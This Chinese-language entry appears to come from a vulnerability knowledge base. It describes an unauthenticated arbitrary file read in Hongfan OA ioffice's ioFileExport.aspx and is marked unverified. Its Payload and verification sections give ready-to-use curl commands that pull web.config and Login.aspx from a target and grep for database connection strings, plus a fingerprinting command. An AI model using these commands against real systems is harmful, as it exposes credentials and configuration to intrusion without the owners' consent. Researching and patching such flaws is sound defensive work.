---
title: 红帆OA ioffice ioFileExport.aspx 任意文件读取漏洞
severity: high
product: hongfan-oa
versions: all versions
keywords: HONGFAN-FILE-READ, file_read, 无需认证, 国产, oa, 红帆, ioffice, hongfan-oa
entry: 确认目标为红帆OA
verified: false
sources: WgpSec AboutSecurity · Vuln/web/hongfan-oa/HONGFAN-FILE-READ.md
---

## 指纹

- 红帆
- ioffice

## 漏洞描述

红帆OA（ioffice）的 ioFileExport.aspx 文件存在任意文件读取漏洞，url 参数直接接受任意路径作为输入，攻击者无需认证即可读取 web.config 等敏感配置文件，获取数据库连接字符串及其他敏感信息。

## 影响版本

- 红帆OA ioffice（所有已知版本）

## 前置条件

- 无需认证
- 目标运行红帆OA ioffice

## 利用步骤

1. 确认目标为红帆OA
2. 通过 ioFileExport.aspx 的 url 参数指定文件路径
3. 读取 web.config 和其他敏感文件

## Payload

```bash
# 读取 web.config
curl -s "http://target/ioffice/prg/set/iocom/ioFileExport.aspx?url=/ioffice/web.config&filename=test.txt&ContentType=application/octet-stream"

# 读取登录页面源码
curl -s "http://target/ioffice/prg/set/iocom/ioFileExport.aspx?url=/ioffice/Login.aspx&filename=test.txt&ContentType=application/octet-stream"
```

## 验证方法

```bash
curl -s "http://target/ioffice/prg/set/iocom/ioFileExport.aspx?url=/ioffice/web.config&filename=test.txt&ContentType=application/octet-stream" | grep -i "connectionString\|appSettings"
```

## 指纹确认

```bash
curl -s "http://target/ioffice/" | grep -i "红帆\|ioffice"
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/hongfan-oa/HONGFAN-FILE-READ.md`
